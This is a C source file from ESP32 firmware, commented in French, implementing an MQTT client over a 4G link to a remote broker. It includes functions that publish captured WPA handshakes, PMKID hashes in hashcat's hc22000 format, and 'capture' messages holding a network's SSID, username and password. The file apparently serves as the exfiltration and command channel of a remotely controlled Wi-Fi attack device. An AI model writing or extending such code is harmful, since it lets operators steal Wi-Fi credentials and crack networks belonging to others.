#include <inttypes.h>
#include <stdbool.h>
#include <stdio.h>      // snprintf (MAC du PMKID)
#include <string.h>     // strerror
#include "esp_check.h"
#include "esp_log.h"
#include "cJSON.h"
#include "diag.h"
#include "cloud.h"
#include "cloud_priv.h"

// F11 : client MQTT par-dessus PPP. esp-mqtt gère TCP, keepalive, reconnexion et outbox dans sa
// propre tâche ; on ne fait que réagir aux événements. Le handler tourne dans la tâche MQTT, dont
// la pile est en PSRAM (CONFIG_MQTT_TASK_STACK_ON_EXTERNAL_MEMORY) : ni commande AT, ni attente,
// ni écriture flash/NVS ici (cache désactivé pendant une écriture flash -> PSRAM inaccessible).

static const char *TAG = "cloud";

esp_mqtt_client_handle_t g_mqtt;
EventGroupHandle_t s_eg;
static volatile uint32_t s_connects, s_disconnects;     // F11-07

#define PUBACK_RING 8
static volatile int s_puback[PUBACK_RING] = {-1, -1, -1, -1, -1, -1, -1, -1};
static volatile unsigned s_puback_pos;

esp_err_t cloud_publish_job_state(const char *job, esp_err_t err)
{
    if (g_mqtt == NULL) {
        return ESP_ERR_INVALID_STATE;
    }
    cJSON *o = cJSON_CreateObject();
    if (o == NULL) {
        return ESP_ERR_NO_MEM;
    }
    cJSON_AddStringToObject(o, "cmd", "job");
    cJSON_AddStringToObject(o, "job", job != NULL ? job : "?");
    cJSON_AddBoolToObject(o, "ok", err == ESP_OK);
    cJSON_AddStringToObject(o, "err", esp_err_to_name(err));
    char *body = cJSON_PrintUnformatted(o);
    cJSON_Delete(o);
    if (body == NULL) {
        return ESP_ERR_NO_MEM;
    }
    int mid = esp_mqtt_client_publish(g_mqtt, TOPIC("ack"), body, (int)strlen(body), 1, 0);
    cJSON_free(body);
    return mid < 0 ? ESP_FAIL : ESP_OK;
}

esp_err_t cloud_publish_handshake(const char *bssid, const char *ssid, const char *sta, const char *hash)
{
    if (g_mqtt == NULL) {
        return ESP_ERR_INVALID_STATE;
    }
    cJSON *o = cJSON_CreateObject();
    if (o == NULL) {
        return ESP_ERR_NO_MEM;
    }
    cJSON_AddStringToObject(o, "cmd", "handshake");
    cJSON_AddStringToObject(o, "bssid", bssid != NULL ? bssid : "");
    cJSON_AddStringToObject(o, "ssid", ssid != NULL ? ssid : "");
    cJSON_AddStringToObject(o, "sta", sta != NULL ? sta : "");
    cJSON_AddStringToObject(o, "hash", hash != NULL ? hash : "");
    char *body = cJSON_PrintUnformatted(o);
    cJSON_Delete(o);
    if (body == NULL) {
        return ESP_ERR_NO_MEM;
    }
    int mid = esp_mqtt_client_publish(g_mqtt, TOPIC("ack"), body, (int)strlen(body), 1, 0);
    cJSON_free(body);
    return mid < 0 ? ESP_FAIL : ESP_OK;
}

esp_err_t cloud_publish_capture(const char *ssid, const char *user, const char *pass)
{
    if (g_mqtt == NULL) {
        return ESP_ERR_INVALID_STATE;
    }
    cJSON *o = cJSON_CreateObject();
    if (o == NULL) {
        return ESP_ERR_NO_MEM;
    }
    cJSON_AddStringToObject(o, "cmd", "capture");
    cJSON_AddStringToObject(o, "ssid", ssid != NULL ? ssid : "");
    cJSON_AddStringToObject(o, "user", user != NULL ? user : "");
    cJSON_AddStringToObject(o, "pass", pass != NULL ? pass : "");
    char *body = cJSON_PrintUnformatted(o);
    cJSON_Delete(o);
    if (body == NULL) {
        return ESP_ERR_NO_MEM;
    }
    int mid = esp_mqtt_client_publish(g_mqtt, TOPIC("ack"), body, (int)strlen(body), 1, 0);
    cJSON_free(body);
    return mid < 0 ? ESP_FAIL : ESP_OK;
}

esp_err_t cloud_publish_pmkid(const uint8_t bssid[6], const char *ssid, const char *hc22000,
                              bool found)
{
    if (g_mqtt == NULL) {
        return ESP_ERR_INVALID_STATE;
    }
    char mac[18];                       // "aa:bb:cc:dd:ee:ff" + NUL
    snprintf(mac, sizeof mac, "%02x:%02x:%02x:%02x:%02x:%02x",
             (unsigned)bssid[0], (unsigned)bssid[1], (unsigned)bssid[2],
             (unsigned)bssid[3], (unsigned)bssid[4], (unsigned)bssid[5]);
    cJSON *o = cJSON_CreateObject();
    if (o == NULL) {
        return ESP_ERR_NO_MEM;
    }
    cJSON_AddStringToObject(o, "cmd", "pmkid");
    cJSON_AddBoolToObject(o, "ok", found);
    cJSON_AddStringToObject(o, "bssid", mac);
    cJSON_AddStringToObject(o, "ssid", ssid != NULL ? ssid : "");
    cJSON_AddStringToObject(o, "hc22000", hc22000 != NULL ? hc22000 : "");
    char *body = cJSON_PrintUnformatted(o);
    cJSON_Delete(o);
    if (body == NULL) {
        return ESP_ERR_NO_MEM;
    }
    int mid = esp_mqtt_client_publish(g_mqtt, TOPIC("ack"), body, (int)strlen(body), 1, 0);
    cJSON_free(body);
    return mid < 0 ? ESP_FAIL : ESP_OK;
}

bool cloud_puback_seen(int mid)
{
    for (int i = 0; i < PUBACK_RING; i++) {
        if (s_puback[i] == mid) {
            return true;
        }
    }
    return false;
}

static void log_error(const esp_mqtt_error_codes_t *eh)
{
    if (eh == NULL) {
        ESP_LOGE(TAG, "erreur sans détail");
        return;
    }
    switch (eh->error_type) {
    case MQTT_ERROR_TYPE_TCP_TRANSPORT:
        ESP_LOGE(TAG, "transport (TCP) : esp_tls=0x%x (%s), errno=%d (%s)",
                 eh->esp_tls_last_esp_err, esp_err_to_name(eh->esp_tls_last_esp_err),
                 eh->esp_transport_sock_errno, strerror(eh->esp_transport_sock_errno));
        break;
    case MQTT_ERROR_TYPE_CONNECTION_REFUSED:
        // 1 protocole, 2 identifiant client rejeté, 3 serveur indisponible, 4 identifiants, 5 non autorisé
        ESP_LOGE(TAG, "refusé par le broker : code %d%s", eh->connect_return_code,
                 eh->connect_return_code == MQTT_CONNECTION_REFUSE_BAD_USERNAME ||
                 eh->connect_return_code == MQTT_CONNECTION_REFUSE_NOT_AUTHORIZED
                 ? " (identifiants MQTT_USER/MQTT_PASS de secrets.h ?)" : "");
        break;
    default:
        ESP_LOGE(TAG, "erreur type %d", eh->error_type);
        break;
    }
}

static void on_mqtt(void *arg, esp_event_base_t base, int32_t id, void *data)
{
    (void)arg; (void)base;
    esp_mqtt_event_handle_t e = data;
    switch ((esp_mqtt_event_id_t)id) {
    case MQTT_EVENT_CONNECTED:
        s_connects++;
        xEventGroupSetBits(s_eg, BIT_CONNECTED);
        // F11-02 : à CHAQUE connexion (la session n'est pas persistante) ; non bloquant, part dans l'outbox.
        esp_mqtt_client_publish(g_mqtt, TOPIC("status"), "online", 0, 1, 1);
        esp_mqtt_client_subscribe(g_mqtt, TOPIC("cmd"), 1);
        ESP_LOGI(TAG, "connecté au broker (n°%" PRIu32 ") : online publié, abonné à " TOPIC("cmd"),
                 s_connects);
        diag_print_mem("mqtt");
        break;
    case MQTT_EVENT_DISCONNECTED:
        s_disconnects++;
        xEventGroupClearBits(s_eg, BIT_CONNECTED);
        ESP_LOGW(TAG, "déconnecté du broker (n°%" PRIu32 "), nouvel essai dans %d s",
                 s_disconnects, MQTT_RECONNECT_MS / 1000);
        break;
    case MQTT_EVENT_SUBSCRIBED:
        ESP_LOGD(TAG, "abonnement confirmé (msg %d)", e->msg_id);
        break;
    case MQTT_EVENT_PUBLISHED:                              // PUBACK d'un message QoS 1 (F12)
        s_puback[s_puback_pos++ % PUBACK_RING] = e->msg_id;
        xEventGroupSetBits(s_eg, BIT_PUBACK);
        break;
    case MQTT_EVENT_DATA:
        ESP_LOGD(TAG, "reçu %.*s : %d o", e->topic_len, e->topic, e->total_data_len);
        commands_on_data(e);                                    // F13 (seul abonnement : cmd)
        break;
    case MQTT_EVENT_ERROR:
        log_error(e->error_handle);
        break;
    default:
        break;
    }
}

esp_err_t cloud_start(void)
{
    ESP_RETURN_ON_ERROR(cloud_queue_init(), TAG, "file des sessions");   // F12 : avant session_start()
    s_eg = xEventGroupCreate();
    ESP_RETURN_ON_FALSE(s_eg, ESP_ERR_NO_MEM, TAG, "event group");
    const esp_mqtt_client_config_t cfg = {
        .broker.address.uri = MQTT_URI,
        // TLS (F11-06) : URI en mqtts://…:8883 et .broker.verification.* (plus tard)
        .credentials.client_id = DEVICE_ID,                 // unique sur le broker (F11-01)
#ifdef MQTT_USER
        .credentials.username = MQTT_USER,                  // secrets.h, hors dépôt
        .credentials.authentication.password = MQTT_PASS,
#endif
        .session.keepalive = MQTT_KEEPALIVE_S,
        .session.disable_clean_session = false,             // session non persistante (cmd hors ligne perdue)
        .session.last_will = {                              // F11-03
            .topic = TOPIC("status"), .msg = "offline", .msg_len = 7, .qos = 1, .retain = 1,
        },
        .network.reconnect_timeout_ms = MQTT_RECONNECT_MS,
        .network.timeout_ms = MQTT_NET_TIMEOUT_MS,
        .session.message_retransmit_timeout = MQTT_RETRANSMIT_MS, // 1 s par défaut : doublons sur 4G lente
        .buffer.size = 2048,
        .buffer.out_size = MSG_MAX_BYTES + 256,             // un message WiGLE complet (F12)
    };
    g_mqtt = esp_mqtt_client_init(&cfg);
    ESP_RETURN_ON_FALSE(g_mqtt, ESP_ERR_NO_MEM, TAG, "esp_mqtt_client_init");
    ESP_RETURN_ON_ERROR(esp_mqtt_client_register_event(g_mqtt, MQTT_EVENT_ANY, on_mqtt, NULL), TAG, "event");
    ESP_RETURN_ON_ERROR(esp_mqtt_client_start(g_mqtt), TAG, "start");
#ifdef MQTT_USER
    ESP_LOGI(TAG, "client MQTT démarré : %s, id %s, utilisateur %s", MQTT_URI, DEVICE_ID, MQTT_USER);
#else
    ESP_LOGW(TAG, "client MQTT démarré SANS identifiants (MQTT_USER absent de secrets.h) : %s", MQTT_URI);
#endif
    return cloud_task_start();                                  // F12 : envoi des sessions
}

esp_err_t cloud_restart(void)
{
    ESP_RETURN_ON_FALSE(g_mqtt, ESP_ERR_INVALID_STATE, TAG, "client non créé");
    esp_mqtt_client_stop(g_mqtt);                               // efface aussi BIT_CONNECTED (DISCONNECTED)
    xEventGroupClearBits(s_eg, BIT_CONNECTED);
    return esp_mqtt_client_start(g_mqtt);
}

bool cloud_is_connected(void)
{
    return s_eg != NULL && (xEventGroupGetBits(s_eg) & BIT_CONNECTED) != 0;
}

void cloud_get_stats(uint32_t *connects, uint32_t *disconnects)
{
    if (connects) *connects = s_connects;
    if (disconnects) *disconnects = s_disconnects;
}
